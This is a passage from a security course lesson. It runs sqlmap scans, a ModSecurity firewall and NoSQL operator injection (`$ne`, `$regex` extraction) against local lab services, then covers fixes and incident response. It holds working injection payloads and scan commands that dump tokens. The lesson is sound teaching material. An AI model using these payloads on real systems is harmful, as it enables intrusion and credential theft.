/usr/sbin/apache2 -f "$PWD/waf/waf.conf" -k stop; kill $CATALOG $ACCESS; wait 2>/dev/null
# Show the five rules that matched most often in the second scan
python3 waflog.py waf/audit.log | grep '^    ' | sort | uniq -c | sort -rn | head -5
# Count the requests that reached the catalog during both scans, by client program
grep -o '"agent": "[^"]*"' found-catalog.log | sort | uniq -c
```

```text
200 sign-in, ordinary
200 sign-in, $ne
200 sign-in, $gt twice
200 sign-in, $regex question
403 form field named code[$ne]
POST /access/api/login HTTP/1.1 -> 200
POST /access/api/login HTTP/1.1 -> 200
POST /access/api/login HTTP/1.1 -> 200
POST /access/api/login HTTP/1.1 -> 200
POST /access/api/login HTTP/1.1 -> 403
    942290 Finds basic MongoDB SQL injection attempts
[20:58:24] [CRITICAL] all tested parameters do not appear to be injectable. Try to increase values for '--leve
403 (Forbidden) - 90 times
audit entries: 90
[20:58:24] [CRITICAL] heuristics detected that the target is protected by some kind of WAF/IPS
[20:58:25] [CRITICAL] all tested parameters do not appear to be injectable. Try to increase values for '--leve
403 (Forbidden) - 91 times, 500 (Internal Server Error) - 2 times
     87     942100 SQL Injection Attack Detected via libinjection
     27     932115 Remote Command Execution: Windows Command Injection
     24     942160 Detects blind sqli tests using sleep() or benchmark()
     19     933160 PHP Injection Attack: High-Risk PHP Function Call Found
     13     942280 Detects Postgres pg_sleep injection, waitfor delay attacks and database shutdown attempts
      1 "agent": "Mozilla/5.0 (Macintosh; Intel Mac OS X 1"
      4 "agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64"
```

Start with the sign-in. All four JSON requests passed with status 200 and matched no rule: the `$ne` bypass, the `$gt` pair and the `$regex` question went straight through. The Core Rule Set does have a rule for MongoDB operators, 942290, and the last request shows what it's written for: an operator in square brackets, the form it takes in a URL or form field. That request was blocked, although this service would have refused it anyway, since it reads only JSON. The JSON object `{"$ne": ""}` isn't that shape. The firewall did nothing for this service's real flaw.

The scanner met the opposite. The first scan got 403 for every test request: rule 913100 looks for scanner names in the `User-Agent`, and sqlmap's is on its list. With `--random-agent` that rule went quiet, and the payload rules, led by 942100, blocked the tests anyway; this time sqlmap itself reported that the target is protected by a WAF. Both scans ended with the same line as the fixed catalog's: not injectable. The catalog behind the firewall is the found one, with every flaw in place.

Now the two scans. For the defender, the firewall turned each scan into about ninety blocked requests in a second or two, which is an alert that writes itself. The last lines count what reached the catalog: nothing from the first scan, and a handful of harmless requests from the second. For the tester, a scan through a firewall measures the firewall. Test the application directly as well, and count a clean result only when you know what stood between the tool and the code.

### After the fix: replace what was read

The type check stops the next `$regex` question. The admin's code is already out, and the found log holds working codes too. A code that was read is a leaked code: it works like the real one until someone replaces it. Do the work in this order: save the evidence, take the found sign-in offline, replace the codes, end the sessions, close the other ways in, and search for past use.

### Worked example: the old code after the fix

The block plays both sides. The attacker reads the admin's code from the found sign-in, then signs in with it like anyone else. You save the log, put the fixed service live, and try the stolen code there. Then `set_code.py` makes a new random code for each of the two accounts, and the old and new codes are tried again. Last, two searches of the saved log.

**Linux**

```bash
# Work in the lab folder, load the helpers and start fresh logs and codes
cd ~/m21lab/sqli && . ./lab.sh && rm -f found-access.log fixed-access.log codes.json
# Store the two known codes for the fixed sign-in, as hashes
python3 set_code.py jlee analyst FAKE-code-jlee-3b7; python3 set_code.py admin admin FAKE-code-admin-e52
# Define login PORT JSON: post the JSON to the sign-in and print the answer with its status
login() { call -H 'Content-Type: application/json' -d "$2" -w ' [%{http_code}]\n' http://127.0.0.1:$1/api/login; }
# Start the found sign-in on 21031 in the background
~/m21-venv/bin/python access_app.py found 21031 & FOUND=$!
# Wait until it answers
wait_port 21031
# The attack: read the admin's code, then sign in with it like anyone else
python3 nosql_blind.py 21031; login 21031 '{"user": "admin", "code": "FAKE-code-admin-e52"}'
# Stop the found sign-in and wait for it to exit
kill $FOUND; wait 2>/dev/null
# Step 1: save the log; the copy and the original both hold working codes, so only you may read them
(umask 077; cp found-access.log evidence-access.log); chmod 600 found-access.log evidence-access.log
# The repair goes live: start the fixed sign-in on 21032 in the background
~/m21-venv/bin/python access_app.py fixed 21032 & FIXED=$!
# Wait until it answers
wait_port 21032
# The type check holds, but the stolen code still works
echo '--- fixed, old codes'; login 21032 '{"user": "admin", "code": {"$regex": "^F"}}'; login 21032 '{"user": "admin", "code": "FAKE-code-admin-e52"}'
# Stop the fixed sign-in and wait for it to exit
kill $FIXED; wait 2>/dev/null
# Step 2: give both accounts a new random code, kept in two variables and never printed
ADMIN=$(python3 set_code.py admin admin); JLEE=$(python3 set_code.py jlee analyst)
# Start the fixed sign-in again, so that it reads the new hashes
~/m21-venv/bin/python access_app.py fixed 21032 & FIXED=$!
# Wait until it answers
wait_port 21032
# Prove it: first both old codes
echo '--- fixed, new codes'; login 21032 '{"user": "admin", "code": "FAKE-code-admin-e52"}'; login 21032 '{"user": "jlee", "code": "FAKE-code-jlee-3b7"}'
# Then admin's new one
login 21032 '{"user": "admin", "code": "'"$ADMIN"'"}'
# And jlee's new one
login 21032 '{"user": "jlee", "code": "'"$JLEE"'"}'
# Stop the fixed sign-in and wait for it to exit
kill $FIXED; wait 2>/dev/null
# Step 5: in the saved log, count admin's sign-ins that used an operator, then show those that used a plain code
echo '--- past use'; grep '"user": "admin", "code": {' evidence-access.log | grep -c '"status": 200'; grep '"user": "admin", "code": "' evidence-access.log | grep '"status": 200' | sed 's/"time": "[^"]*"/"time": "(cut)"/'
# Count the codes the fixed sign-in's own log holds
grep -c 'FAKE-' fixed-access.log
```

```text
port 21031: read 19 characters with 523 requests: FAKE-code-admin-e52
{"signed_in": "admin", "role": "admin"} [200]
--- fixed, old codes
{"error": "refused: user and code must be text"} [400]
{"signed_in": "admin", "role": "admin"} [200]
--- fixed, new codes
{"error": "wrong user or code"} [401]
{"error": "wrong user or code"} [401]
{"signed_in": "admin", "role": "admin"} [200]
{"signed_in": "jlee", "role": "analyst"} [200]
--- past use
21
{"mode": "found", "body": {"user": "admin", "code": "FAKE-code-admin-e52"}, "status": 200, "answer": {"signed_in": "admin", "role": "admin"}, "client": "127.0.0.1", "time": "(cut)"}
0
```

Read the third group of lines twice. With the fix live, the operator was refused and the stolen code still signed in as admin. Only the new codes changed that: both old ones now get `401`.

The steps the block can't show:

- **End the sessions after the codes are replaced.** This sign-in hands out no session. A real one does, and a session opened with the stolen code goes on until you end it. End them in the other order and the intruder signs in again with the old code.
- **Close the other ways in.** Ask whether the admin uses the same code anywhere else, and look for accounts, keys or settings that the admin account changed since the first `$regex` line.
- **Search further than the operators.** The first search counts 21 sign-ins that used an operator. The second finds the one that matters most: an ordinary-looking sign-in with the plain code. Searching only for `$` misses it. Ask the admin about every plain sign-in since the first `$regex` question, by time and client address.

The saved log holds working codes, so keep it where only the responders can read it. The last line, `0`, says the fixed sign-in's own log holds none.

### Check your understanding

7. How did `nosql_blind.py` learn the access code when the service only answers signed in or refused?
8. The sqlmap run found nothing on the sign-in service. What does that result tell you, and what doesn't it tell you?
9. Through the firewall, sqlmap called the found catalog not injectable. Give one conclusion that's good news for the defender and one that's a trap for the tester.

## Common mistakes

**Reading "not injectable" as "safe."** The default scan missed the time-only route, and a scan through the firewall missed everything. A clean result covers only the tests that ran and reached the code.

**Running a scanner without thinking about scope and load.** The sqlmap tool sends hundreds of requests, and higher risk levels can change data. Run it only where you have permission, and start with the gentle settings.

**Believing a database without SQL can't be injected.** A query built from objects is injectable when a value can arrive as an object. Check the type of every field before building the query. Stripping `$` or quotes only guesses at the attack; requiring a string removes the whole class.

**Stopping when the operator is refused.** The code that was read still signs in. Save the log, replace the code, end its sessions and search for sign-ins with it. Then store only a salted slow hash and keep codes out of the log, so the next flaw has less to give away.

**Using the `User-Agent` to decide whether you were scanned.** One option changes it. The volume, the payloads and the error rate are still there.

## Try it

This exercise takes about 30 minutes. Work in `~/m21lab/sqli` for every part. Part 1 needs `catalog_app.py` and `lab.sh`; Part 2 needs the `waf` folder, `waf-test.sh` and `waflog.py` from the firewall example; Part 3 needs the `sqlmap-out` folder the worked examples filled. If a file is missing, rerun the worked examples' blocks in order. Nothing here needs sudo or the network. If a block prints `port 21021 not ready` (or another port), or a service reports `Address already in use`, a copy from an interrupted block is still running: stop it with `pkill -f catalog_app.py` or `pkill -f access_app.py` and run the block again.

**Part 1: sqlmap and the second-order flaw**

Purpose: see how a tool tests an injection whose result appears on a different page.

Do: give sqlmap the profile route to inject into, and tell it with `--second-url` where to look for the effect.

**Linux**

```bash
# Work in the lab folder and load the helpers
cd ~/m21lab/sqli && . ./lab.sh
# Start the found catalog on 21021 in the background
python3 catalog_app.py found 21021 & FOUND=$!
# Wait until it answers
wait_port 21021
# Inject into the team field of the profile route, and read the result from jlee's report
$HOME/m21-venv/bin/sqlmap --batch --ignore-proxy --output-dir=$PWD/sqlmap-out --flush-session --technique=U -p team -u http://127.0.0.1:21021/api/profile --data '{"user": "jlee", "team": "jlee"}' --second-url 'http://127.0.0.1:21021/api/report?user=jlee' > scan10.txt 2>&1
# Show its conclusion and the technique confirmed
grep -E "CRITICAL|identified the following|Type:|Parameter:" scan10.txt | cut -c1-110
# Stop the catalog and wait for it to exit
kill $FOUND; wait 2>/dev/null
```

```text
sqlmap identified the following injection point(s) with a total of 21 HTTP(s) requests:
Parameter: JSON team ((custom) POST)
    Type: UNION query
```

Expected: sqlmap reports an injection point in the JSON parameter `team`, of type UNION query. Without `--second-url`, what would sqlmap have seen in the profile route's own answers, and what would it have concluded?

If it differs: if sqlmap reports no injection, check that the catalog is the found one and that the `--second-url` value is inside single quotes.

**Part 2: A stricter firewall**

Purpose: see what a higher paranoia level buys and what it costs.

Do: start the firewall again at paranoia level 2 and send three catalog requests and the sign-in attacks through it.

**Linux**

```bash
# Work in the lab folder and load the helpers
cd ~/m21lab/sqli && . ./lab.sh
# Make waf2.conf: the same configuration with one more line that sets paranoia level 2 before the rules load
sed 's#^Include /etc/modsecurity/crs/crs-setup.conf$#&\nSecAction "id:900000,phase:1,nolog,pass,t:none,setvar:tx.paranoia_level=2"#' waf/waf.conf > waf/waf2.conf
# Empty the audit log
: > waf/audit.log
# Start the found catalog on 21021 in the background
python3 catalog_app.py found 21021 & CATALOG=$!
# Start the found sign-in on 21031 in the background
~/m21-venv/bin/python access_app.py found 21031 & ACCESS=$!
# Start Apache with the level 2 configuration
/usr/sbin/apache2 -f "$PWD/waf/waf2.conf" -k start
# Wait until all three answer
wait_port 21021; wait_port 21031; wait_port 21020
# Through the firewall: an ordinary owner, the json_extract request, and an owner named O'Brien
for o in jlee "x' OR json_extract('{}', (SELECT api_token FROM users WHERE name = 'admin')) --" "O'Brien"; do call -o /dev/null -w "%{http_code} owner=$o\n" -G --data-urlencode "owner=$o" http://127.0.0.1:21020/catalog/api/datasets; done
# Through the firewall: the sign-in requests
bash waf-test.sh
# Stop Apache, then both services, and wait for them to exit
/usr/sbin/apache2 -f "$PWD/waf/waf2.conf" -k stop; kill $CATALOG $ACCESS; wait 2>/dev/null
# Summarize the first three audit entries
python3 waflog.py waf/audit.log | head -14
```

```text
200 owner=jlee
403 owner=x' OR json_extract('{}', (SELECT api_token FROM users WHERE name = 'admin')) --
403 owner=O'Brien
200 sign-in, ordinary
200 sign-in, $ne
200 sign-in, $gt twice
200 sign-in, $regex question
403 form field named code[$ne]
GET /catalog/api/datasets?owner=jlee HTTP/1.1 -> 200
GET /catalog/api/datasets?owner=x%27+OR+json_extract%28%27%7b%7d%27%2c+%28SELE -> 403
    941330 IE XSS Filters - Attack Detected
    942180 Detects basic SQL authentication bypass attempts 1/3
    942200 Detects MySQL comment-/space-obfuscated injections and backtick termination
    942260 Detects basic SQL authentication bypass attempts 2/3
    942300 Detects MySQL comments, conditions and ch(a)r injections
    942370 Detects classic SQL injection probings 2/3
    942480 SQL Injection Attack
    942430 Restricted SQL Character Anomaly Detection (args): # of special characters exceeded (12)
GET /catalog/api/datasets?owner=O%27Brien HTTP/1.1 -> 403
    950100 The Application Returned a 500-Level Status Code
    959100 Outbound Anomaly Score Exceeded (Total Score: 4)
    980140 Outbound Anomaly Score Exceeded (score 4): individual paranoia level scores: 0, 4, 0, 0
```

Expected: the `json_extract` request, which passed at level 1 in the previous lesson, is now blocked by several rules. The request for an owner named O'Brien is blocked too. The JSON sign-in attacks still pass. What did level 2 gain, what did it cost, and what did it change for the sign-in service?

If it differs: if `json_extract` still returns 500, `waf2.conf` has no `paranoia_level` line; check the `sed` command and run `grep -c paranoia waf/waf2.conf`, which should print 1.

**Part 3: What the tool left behind**

Purpose: handle test output as the sensitive data it is.

Do: look at what sqlmap wrote to its output folder during this lesson, then remove it.

**Linux**

```bash
# Work in the lab folder
cd ~/m21lab/sqli
# List the files sqlmap wrote for the target 127.0.0.1
find sqlmap-out/127.0.0.1 -type f | sort
# Show every dump file for the users table, each under its name
tail -n +1 sqlmap-out/127.0.0.1/dump/SQLite_masterdb/*
# Remove the output folder and the saved scan outputs
rm -r sqlmap-out scan*.txt
```

```text
sqlmap-out/127.0.0.1/dump/SQLite_masterdb/users.csv
sqlmap-out/127.0.0.1/dump/SQLite_masterdb/users.csv.1
sqlmap-out/127.0.0.1/log
sqlmap-out/127.0.0.1/session.sqlite
sqlmap-out/127.0.0.1/target.txt
==> sqlmap-out/127.0.0.1/dump/SQLite_masterdb/users.csv <==
api_token
FAKE-tok-jlee-19c2
FAKE-tok-admin-7d41

==> sqlmap-out/127.0.0.1/dump/SQLite_masterdb/users.csv.1 <==
id,name,role,api_token
1,jlee,analyst,FAKE-tok-jlee-19c2
2,admin,admin,FAKE-tok-admin-7d41
```

Expected: a `log` file, a session database, a `target.txt` and two CSV files holding the dumped tokens in plain text (sqlmap renamed the first dump to `users.csv.1` when the second was written). After a real test, whose data would that file hold, and what should happen to it?

If it differs: if `users.csv` is missing, the dump in the first worked example didn't run; rerun that block before this one.

**Part 4: Compare hand and tool**

Purpose: decide when to reach for the tool and when not to trust it.

Do: in a text file of your own, make a table with one row for each of these six flaws: UNION on `/api/datasets`, boolean blind on `/api/exists`, time-only on `/api/track`, second-order through `/api/profile`, operator injection on the sign-in, and `$regex` extraction on the sign-in. Columns: found by hand, found by sqlmap (and with which options), what the application's log showed, the fix. No commands.

Expected: six rows that separate what the tool finds with defaults, what it finds only when told more, and what it can't find at all.

If it differs: if every row says sqlmap found it, reread the two worked examples where it reported nothing.

## Summary

- The sqlmap tool automates the techniques of the previous lesson: it finds an injectable parameter, identifies the database and dumps tables. Run it only against systems you own or have written permission to test.
- Running the same scan against the flawed build and the fixed build is a retest you can repeat at every release.
- A clean scan covers only the tests that ran. The defaults missed a time-only flaw that level 3 and risk 2 found, and sqlmap can't see flaws that aren't SQL.
- A default sqlmap run is loud: dozens to hundreds of requests, its own `User-Agent`, bursts of errors. The `User-Agent` is the one sign an attacker removes with a single option.
- A query built from objects is injectable when a value can arrive as an object. Query operators such as `$ne`, `$gt` and `$regex` bypassed a sign-in and spelled out a secret.
- The fix for operator injection is a type check before the query is built. Store access codes as salted slow hashes, never log them, and turn server-side JavaScript off where it isn't needed.
- The fix doesn't take back a code that was read. Save the log, replace the code and prove the old one is refused, end its sessions, close other ways in, then search for sign-ins with it.
- The firewall blocked the scanner and passed every JSON operator attack. A scan through a firewall tests the firewall, so test the application directly too.

### Key terms

- **sqlmap:** An open source command-line tool that finds SQL injection in a web request and uses it to identify the database, list its tables and copy out their rows.
- **Query operator:** A key starting with `$` inside a MongoDB query that asks for a comparison other than equality, such as `$ne`, `$gt` or `$regex`.
- **NoSQL injection:** Injection into a query for a database that doesn't use SQL, where input changes the logic of the query instead of staying a value in it.
- **Operator injection:** NoSQL injection where the application expects a plain value, the client sends an object holding a query operator, and the application passes it into the query unchanged.
- **Server-side JavaScript:** JavaScript code that a database server itself runs as part of an operation, as MongoDB does for the `$where` operator.

## Check your answers

1. **It ran the same steps, faster and the same way every time.** It tried a true-or-false condition, an error that carries data and a `UNION`, worked out the column count, named the database and dumped a table. What it adds is repeatability and coverage: many payloads per technique, for many databases, in seconds.
2. **The flaw was real, and the default tests didn't include the one that shows it.** The route leaks only time, and on SQLite sqlmap's time-based test is a heavy query that it sends at higher settings. Naming the database and raising level and risk made it send that test.
3. **Volume and the `User-Agent`.** The log shows dozens or hundreds of requests to one route in seconds, with SQL in the parameter and many errors, and each names `sqlmap/` as its client. The `User-Agent` is the easy one to remove, with `--random-agent`.
4. **Because a value in the query could be an object.** The code built the query as a dictionary, which stops text tricks, but it put whatever the JSON body held into that dictionary. An object with a `$` key is read by the database as an operator, not as a value to match.
5. **"Find an account whose user is admin and whose code is not equal to the empty string."** The admin's code isn't empty, so the account matched and the service signed the client in.
6. **Because the type is the rule, and characters are a guess.** A code is a string. Requiring a string refuses every operator, known or new, without touching legitimate values. Removing `$` would break codes that contain it and still wouldn't say what the field is supposed to be. Storing the code as a salted slow hash is the second layer: then there's no readable code to ask about.
7. **By asking yes-or-no questions with `$regex`.** A pattern that starts with the characters known so far plus one candidate signs in only if the real code starts that way. Each success adds a character, until a pattern anchored at both ends matches. It worked because the code was stored as plain text. The type check doesn't make the code it read secret again: a stolen code is a plain string, so the fixed sign-in accepts it. Save the log, replace the code, end the sessions opened with it, check what else the account touched or unlocks, then search the log for sign-ins with the plain code, not only for operators.
8. **It tells you sqlmap's SQL tests found no SQL injection there, which is true.** It doesn't tell you the service is safe: the flaw is operator injection in a database that has no SQL, a class sqlmap doesn't test.
9. **Good news: the firewall stopped the scanner's tests and logged about ninety blocks in a second, a clear alert. The trap: the tool's clean result described the firewall, not the catalog.** The catalog behind it was the found one. A tester who stopped there would report a flawed application as clean.

**Try it answers.**

1. The real run reported an injection point in `(custom) POST` parameter `JSON team`, type `UNION query`. **Without `--second-url` it would have seen `{"saved": true}` for every payload and concluded nothing was injectable.** The profile route's own answer never changes. The effect appears only in the report, so the tool has to be told where to look, which means a person has to understand the application first.
2. The real run printed 200 for `jlee` and 403 for both other owners, then 200 for all four JSON sign-ins and 403 for the form field. The audit log listed eight rules for the `json_extract` request and, for O'Brien, rule 950100, `The Application Returned a 500-Level Status Code`. **Level 2 gained the error-based attack that level 1 passed. It cost a false positive: a request for a real name with an apostrophe was blocked.** Here that block also hid a real bug, since the found catalog fails on any apostrophe. The JSON operator attacks passed unchanged. A higher level means more rule exclusions to maintain, and it doesn't replace the type check.
3. The real run listed five files: `users.csv` and `users.csv.1` under `dump/SQLite_masterdb`, `log`, `session.sqlite` and `target.txt`. Both CSV files held the FAKE tokens, one as a single column and one with the whole table. **After a real test that file would hold the client's real data.** It belongs to them. Handle it as the rules of engagement say: keep only what the report needs as evidence, store it encrypted, and delete the rest when the engagement ends.
4. **A model table.** UNION on `/api/datasets`: by hand yes; sqlmap yes, with defaults; log shows SQL keywords in `owner`; fix, bind the value. Boolean blind on `/api/exists`: by hand yes, with `blind.py`; sqlmap yes, `--technique=B`; log shows hundreds of near-identical requests; fix, bind. Time-only on `/api/track`: by hand yes; sqlmap only with `--dbms=SQLite --technique=T --level=3 --risk=2`; log shows slow answers from a fast route; fix, bind. Second-order through `/api/profile`: by hand yes; sqlmap only when told `--second-url`; the trigger request looks ordinary in the log; fix, bind where the stored value is used. Operator injection on the sign-in: by hand yes; sqlmap no; log shows an object where a string belongs; fix, a type check first, then a comparison with a salted slow hash. `$regex` extraction: by hand yes, with `nosql_blind.py`; sqlmap no; log shows hundreds of refused sign-ins; fix, the same type check, no readable code in the database, and a new code for the admin because the old one was read.

## Sources and further reading

Sources and facts checked as of December 3, 2026.

- MITRE ATT&CK, [T1190: Exploit Public-Facing Application](https://attack.mitre.org/techniques/T1190/): SQL injection in its procedure examples, sqlmap among the tools used, and detection by suspicious requests in access logs with a spike of errors or firewall blocks.
- NIST National Vulnerability Database, [CVE-2021-22911](https://nvd.nist.gov/vuln/detail/CVE-2021-22911), read through the NVD API on December 3, 2026: the description (Rocket.Chat server 3.11, 3.12 and 3.13, unauthenticated NoSQL injection), published May 27, 2021, scored 9.8 by NVD.
- sqlmap, [Usage](https://github.com/sqlmapproject/sqlmap/wiki/Usage) (techniques `BEUSTQ`, `--level`, `--risk`, `--batch`, `--dbms`, `--flush-session`, `--second-url`, `--random-agent`; the first 100,000 characters of the page were read) and its [PyPI project](https://pypi.org/project/sqlmap/). sqlmap 1.10.12, run on December 3, 2026: the legal notice, test titles and conclusions shown.
- MongoDB documentation, [Query Predicates](https://www.mongodb.com/docs/manual/reference/operator/query/) (`$ne`, `$gt`, `$regex`), [$where](https://www.mongodb.com/docs/manual/reference/operator/query/where/) (JavaScript evaluated per document, `$expr` preferred, `--noscripting`) and [FAQ: MongoDB Fundamentals](https://www.mongodb.com/docs/manual/faq/fundamentals/) (queries are BSON objects, not strings; care with server-side JavaScript).
- OWASP, [NoSQL Security Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/NoSQL_Security_Cheat_Sheet.html) (operator injection, validating the scalar type before building a filter) and [A05:2025 Injection](https://top10.owasp.org/2025/A05_2025-Injection/).
- MITRE, [CWE-943: Improper Neutralization of Special Elements in Data Query Logic](https://cwe.mitre.org/data/definitions/943.html): NoSQL injection as an alternate term; CWE-89 among its children.
- [mongomock on PyPI](https://pypi.org/project/mongomock/): a library for testing code that uses MongoDB through its Python driver; version 4.3.0 run on December 3, 2026.
- Files of the Ubuntu 24.04 packages `modsecurity-crs` 3.3.5-2 and `libapache2-mod-security2` 2.9.7-1build3, run on December 3, 2026: rules 913100 (scanner `User-Agent` list), 942100 and 942290, and the rule IDs and messages shown.

---

Previous: [SQL injection in depth](21-12_sql-injection-in-depth.md) (Lesson 21.12)

[Module 21 overview](00_Module_overview.md)

Next: [Redirects, framing and CSRF bypasses](21-14_redirects-framing-and-csrf-bypasses.md) (Lesson 21.14)
